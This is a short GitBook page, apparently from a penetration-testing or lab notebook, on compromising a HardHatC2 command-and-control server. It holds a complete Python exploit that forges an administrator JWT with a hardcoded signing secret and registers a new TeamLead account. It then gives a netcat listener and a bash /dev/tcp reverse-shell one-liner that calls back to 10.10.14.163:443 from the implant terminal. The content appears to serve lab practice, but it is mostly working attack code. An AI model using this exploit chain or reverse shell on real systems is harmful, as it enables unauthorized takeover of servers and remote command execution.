---
icon: helmet-safety
description: HardHatC2 authentication bypass, forged JWT generation, TeamLead user creation, and implant reverse shell execution.
layout:
  description:
    visible: false
---

# HardHatC2 - 7096

{% hint style="info" %}
HardHatC2 is a multi-user command and control (C2) framework based on C# and .NET, designed for red team engagements and penetration testing. It includes an ASP.NET Team Server, a Blazor .NET client, and integrated C# implants, with support for third-party implants in other languages.
{% endhint %}

<figure><img src="../.gitbook/assets/{CAF9B213-D2BF-438F-920E-62388C3679DA}.png" alt=""><figcaption></figcaption></figure>

## **HardHat C2 Authentication Bypass**

{% embed url="https://blog.sth.sh/hardhatc2-0-days-rce-authn-bypass-96ba683d9dd7" %}

Use the following script to bypass authentication and create a new user:

```python
import jwt  
import datetime  
import uuid  
import requests  
  
rhost = '127.0.0.1:5000'  
  
# Craft Admin JWT  
secret = "jtee43gt-6543-2iur-9422-83r5w27hgzaq"  
issuer = "hardhatc2.com"  
now = datetime.datetime.utcnow()  
  
expiration = now + datetime.timedelta(days=28)  
payload = {  
"sub": "HardHat_Admin",  
"jti": str(uuid.uuid4()),  
"http://schemas.xmlsoap.org/ws/2005/05/identity/claims/nameidentifier": "1",  
"iss": issuer,  
"aud": issuer,  
"iat": int(now.timestamp()),  
"exp": int(expiration.timestamp()),  
"http://schemas.microsoft.com/ws/2008/06/identity/claims/role": "Administrator"  
}  
  
token = jwt.encode(payload, secret, algorithm="HS256")  
print("Generated JWT:")  
print(token)  
  
# Use Admin JWT to create a new user 'sth_pentest' as TeamLead  
burp0_url = f"https://{rhost}/Login/Register"  
burp0_headers = {  
"Authorization": f"Bearer {token}",  
"Content-Type": "application/json"  
}  
burp0_json = {  
"password": "jordan12345",  
"role": "TeamLead",  
"username": "jordan"  
}  
r = requests.post(burp0_url, headers=burp0_headers, json=burp0_json, verify=False)  
print(r.text)
```

The script generates the `jordan` user with the `TeamLead` role.

<figure><img src="../.gitbook/assets/image (766).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/{E9238EDA-497D-4012-8749-D86F6DDA1C96}.png" alt=""><figcaption></figcaption></figure>

## HardHat C2 RCE

In the `ImplantInteract` section, terminal access is available. Running `whoami` shows that the current user is `sergej`.

<figure><img src="../.gitbook/assets/image (767).png" alt=""><figcaption></figcaption></figure>

Establish a reverse shell as `sergej` while listening on port 443:

```bash
nc -nlvp 443
```

Run the following command to initiate the reverse connection:

```bash
bash -c "bash -i >& /dev/tcp/10.10.14.163/443 0>&1"
```

<figure><img src="../.gitbook/assets/{5CF0CBAF-AF14-482B-B5CD-78B0329A1283}.png" alt="" width="563"><figcaption></figcaption></figure>
